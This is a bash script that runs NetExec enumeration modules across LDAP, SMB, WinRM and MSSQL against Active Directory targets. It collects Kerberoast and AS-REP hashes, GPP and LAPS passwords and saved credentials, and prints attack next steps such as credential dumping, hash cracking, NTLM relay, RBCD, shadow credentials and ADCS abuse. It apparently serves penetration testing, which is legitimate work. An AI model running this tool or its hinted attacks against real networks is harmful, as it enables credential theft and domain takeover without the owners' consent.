#!/usr/bin/env bash
#
# nxc-sweep.sh - Run a curated set of NetExec enumeration modules across one or
# more protocols against a target, in one shot, with linpeas-style highlighting
# and "what to do next" hints on findings.
#
# Read-only / enumeration modules only. No exploits, no coercion, no file-write.
# Edit the MODULE arrays below to change what runs (`nxc <proto> -L` lists all).
#
# Output goes to STDOUT by default. Pass -o <dir> to ALSO save clean (no-color)
# per-protocol logs and roast hashes there.
#
set -euo pipefail

# --------------------------------------------------------------------------- #
# Curated SAFE module lists - edit these freely. `nxc <proto> -L` lists all.
# --------------------------------------------------------------------------- #
LDAP_MODULES=(
  maq                 # ms-DS-MachineAccountQuota
  adcs                # find AD CS servers / templates
  ldap-checker        # LDAP signing & channel binding (relay viability)
  get-desc-users      # passwords/hints left in user descriptions
  user-desc           # same idea, all object descriptions
  find-delegation     # unconstrained / constrained / RBCD
  pso                 # fine-grained password policies
  enum_trusts         # domain/forest trusts
  daclread            # readable interesting DACLs
  group-mem           # privileged group membership
  whoami              # what the supplied creds resolve to
  subnets             # AD sites & subnets
  laps                # LAPS passwords readable by this principal
)
SMB_MODULES=(
  gpp_password        # cpassword in SYSVOL Groups.xml
  gpp_autologin       # autologon creds in SYSVOL
  spider_plus         # crawl readable shares for files (read-only)
  pre2k               # pre-Windows-2000 computer accounts
  enum_av             # installed AV/EDR
  veeam               # Veeam stored creds
  winscp              # WinSCP saved sessions
  putty               # PuTTY saved sessions
)
WINRM_MODULES=()
MSSQL_MODULES=(
  mssql_priv          # privesc paths on reachable MSSQL
)

usage() {
  sed -n '2,11p' "$0" | sed 's/^#\{0,1\} \{0,1\}//'
  cat <<'EOF'

Usage:
  ./nxc-sweep.sh -t <target> [-u user] [-p pass | -H hash] [-d domain] [opts]

  -t  target: host, IP, CIDR, or file of hosts (one per line)   (required)
  -u  username                                                  (default: '')
  -p  password
  -H  NT hash (use instead of -p)
  -d  domain / realm
  -P  protocols, comma-separated: ldap,smb,winrm,mssql    (default: ldap,smb)
  -o  ALSO save clean per-proto logs + roast hashes to this dir (default: stdout)
  -M  modules only - skip the native --flag checks
  -k  Kerberos auth (-k)
  -C  disable colors (also honored: NO_COLOR env var)
  -x  extra args passed verbatim to every nxc call (quote them)
  -h  this help

Examples:
  ./nxc-sweep.sh -t 10.10.10.5 -u svc -p 'Passw0rd!' -d corp.local
  ./nxc-sweep.sh -t hosts.txt -u user -H :31d6...  -P ldap,smb,winrm -o loot
  ./nxc-sweep.sh -t 10.10.10.0/24 -P smb            # null-session SMB sweep
EOF
  exit "${1:-0}"
}

# --------------------------------------------------------------------------- #
TARGET=""; USER=""; PASS=""; HASH=""; DOMAIN=""
PROTOCOLS="ldap,smb"; OUTDIR=""; MODULES_ONLY=0; KERBEROS=0; USE_COLOR=1
EXTRA=()

while getopts ":t:u:p:H:d:P:o:x:MkCh" opt; do
  case "$opt" in
    t) TARGET=$OPTARG ;;
    u) USER=$OPTARG ;;
    p) PASS=$OPTARG ;;
    H) HASH=$OPTARG ;;
    d) DOMAIN=$OPTARG ;;
    P) PROTOCOLS=$OPTARG ;;
    o) OUTDIR=$OPTARG ;;
    x) read -r -a EXTRA <<< "$OPTARG" ;;
    M) MODULES_ONLY=1 ;;
    k) KERBEROS=1 ;;
    C) USE_COLOR=0 ;;
    h) usage 0 ;;
    :) echo "error: -$OPTARG needs an argument" >&2; usage 1 ;;
    \?) echo "error: unknown flag -$OPTARG" >&2; usage 1 ;;
  esac
done

[ -z "$TARGET" ] && { echo "error: -t <target> is required" >&2; usage 1; }
command -v nxc >/dev/null 2>&1 || { echo "error: nxc (NetExec) not found in PATH" >&2; exit 1; }
[ -t 1 ] || USE_COLOR=0
[ -n "${NO_COLOR:-}" ] && USE_COLOR=0
if [ -n "$OUTDIR" ]; then mkdir -p "$OUTDIR"; fi

# Colors -------------------------------------------------------------------- #
if [ "$USE_COLOR" -eq 1 ]; then
  RST=$'\e[0m'; CRIT=$'\e[1;91m'; WARN=$'\e[1;93m'
  INFO=$'\e[1;96m'; HDR=$'\e[1;95m'; HINT=$'\e[1;92m'
else
  RST=''; CRIT=''; WARN=''; INFO=''; HDR=''; HINT=''
fi

# Roast flags need a file target. Save into OUTDIR if given, else a temp dir we
# clean up on exit (hashes still print to stdout, so nothing is lost).
if [ -n "$OUTDIR" ]; then
  ROAST_DIR="$OUTDIR"
else
  ROAST_DIR="$(mktemp -d)"
  trap 'rm -rf "$ROAST_DIR"' EXIT
fi
LDAP_NATIVE=(
  --asreproast "$ROAST_DIR/asrep.txt"
  --kerberoasting "$ROAST_DIR/kerb.txt"
  --trusted-for-delegation
  --admin-count
  --gmsa
)
SMB_NATIVE=(--shares --users --groups --pass-pol --rid-brute)
WINRM_NATIVE=()
MSSQL_NATIVE=()

build_auth() {
  AUTH=("$TARGET")
  [ -n "$DOMAIN" ] && AUTH+=(-d "$DOMAIN")
  AUTH+=(-u "$USER")               # empty string -> null/anonymous session
  if [ -n "$HASH" ]; then
    AUTH+=(-H "$HASH")
  else
    AUTH+=(-p "$PASS")             # empty PASS is a valid empty-password attempt
  fi
  [ "$KERBEROS" -eq 1 ] && AUTH+=(-k)
  [ "${#EXTRA[@]}" -gt 0 ] && AUTH+=("${EXTRA[@]}")
  return 0   # never let a false trailing test trip `set -e` on the caller
}
build_auth

# linpeas-style whole-line highlighter: critical=red, check-this=yellow,
# success=green, failure=grey.
colorize() {
  if [ "$USE_COLOR" -ne 1 ]; then cat; return 0; fi
  awk '
    { l=$0 }
    l ~ /Pwn3d!|[Vv]ulnerable|ESC[0-9]|\$krb5(tgs|asrep)|cpassword|UNCONSTRAINED/ {
        printf "\033[1;91m%s\033[0m\n", l; next }
    l ~ /signing *: *(False|None)|Channel Binding|GenericAll|GenericWrite|WriteDacl|WriteOwner|AddKeyCredentialLink|WRITE|DONT_REQ_PREAUTH|LAPS|TRUSTED_TO_AUTH|Machine Account Quota: *[1-9]/ {
        printf "\033[1;93m%s\033[0m\n", l; next }
    l ~ /\[\+\]/ { printf "\033[1;92m%s\033[0m\n", l; next }
    l ~ /\[-\]/  { printf "\033[90m%s\033[0m\n",   l; next }
    { print l }'
}

# Inspect a check's output for high-signal findings and print next-step hints.
scan() {
  local out=$1
  hint() { printf '%b\n' "${HINT}  ┗━► $*${RST}"; }
  grep -qi  'Pwn3d!'                          <<<"$out" && hint "ADMIN on host -> dump creds: nxc smb <t> -u .. -p .. --sam --lsa  (or secretsdump.py)"
  grep -q   '\$krb5asrep'                      <<<"$out" && hint "AS-REP hash -> crack: hashcat -m 18200 hash.txt rockyou.txt"
  grep -q   '\$krb5tgs'                        <<<"$out" && hint "Kerberoast hash -> crack: hashcat -m 13100 hash.txt rockyou.txt"
  grep -qi  'cpassword'                        <<<"$out" && hint "GPP cpassword -> decrypt: gpp-decrypt <blob>  (AES key is public)"
  grep -qiE 'ESC[0-9]+|Vulnerable'             <<<"$out" && hint "ADCS template vuln -> certipy find -vulnerable, then certipy req (see ESCx)"
  grep -qiE 'signing *: *(False|None)'         <<<"$out" && hint "Signing OFF -> relay: ntlmrelayx.py -t ldap://<dc> -smb2support --delegate-access"
  grep -qiE 'GenericAll|GenericWrite|WriteDacl|WriteOwner|AddKeyCredentialLink|\bWRITE\b' <<<"$out" && hint "Writable ACL -> shadow creds (certipy shadow auto) / targeted kerberoast / RBCD"
  grep -qi  'DONT_REQ_PREAUTH'                 <<<"$out" && hint "AS-REP roastable acct -> nxc ldap <t> --asreproast hash.txt"
  grep -qiE 'UNCONSTRAINED'                    <<<"$out" && hint "Unconstrained deleg -> coerce DC auth + capture TGT (krbrelayx / printerbug)"
  grep -qiE 'Machine Account Quota: *[1-9]'    <<<"$out" && hint "MAQ>0 -> add a computer (addcomputer.py) to set up RBCD"
  grep -qi  'laps'                             <<<"$out" && hint "LAPS in play -> read pw: nxc ldap <t> --laps ; then nxc smb --local-auth"
  return 0
}

run_check() {                       # proto, nxc-args...
  local proto=$1; shift
  local out
  out="$(nxc "$proto" "${AUTH[@]}" "$@" 2>&1 || true)"
  printf '%s\n' "$out" | colorize
  [ -n "$OUTDIR" ] && printf '%s\n' "$out" >> "$OUTDIR/$proto.txt"
  scan "$out"
  return 0
}

run_proto() {
  local proto=$1; shift
  local -n modules=$1; shift
  local -n native=$1
  printf '%b\n' "\n${HDR}════════════════════ ${proto^^} ════════════════════${RST}"
  if [ "$MODULES_ONLY" -eq 0 ] && [ "${#native[@]}" -gt 0 ]; then
    printf '%b\n' "${INFO}[*] native checks${RST}"
    run_check "$proto" "${native[@]}"
  fi
  local m
  for m in "${modules[@]}"; do
    printf '%b\n' "${INFO}[*] -M ${m}${RST}"
    run_check "$proto" -M "$m"
  done
}

printf '%b\n' "${HDR}### nxc-sweep -> ${TARGET}  (protocols: ${PROTOCOLS})${RST}"
IFS=',' read -r -a WANTED <<< "$PROTOCOLS"
for proto in "${WANTED[@]}"; do
  case "$proto" in
    ldap)  run_proto ldap  LDAP_MODULES  LDAP_NATIVE ;;
    smb)   run_proto smb   SMB_MODULES   SMB_NATIVE  ;;
    winrm) run_proto winrm WINRM_MODULES WINRM_NATIVE ;;
    mssql) run_proto mssql MSSQL_MODULES MSSQL_NATIVE ;;
    *) echo "warn: unknown protocol '$proto', skipping" >&2 ;;
  esac
done

printf '%b\n' "\n${HDR}### done${RST}"
printf '%b\n' "${INFO}next: feed paths to BloodHound and check ADCS:${RST}"
printf '%b\n' "  bloodhound-python -u <u> -p <p> -d ${DOMAIN:-<domain>} -ns <dc-ip> -c All --zip"
printf '%b\n' "  certipy find -u <u>@${DOMAIN:-<domain>} -p <p> -dc-ip <dc-ip> -vulnerable -stdout"
[ -n "$OUTDIR" ] && printf '%b\n' "${INFO}saved logs -> ${OUTDIR}/${RST}"
exit 0
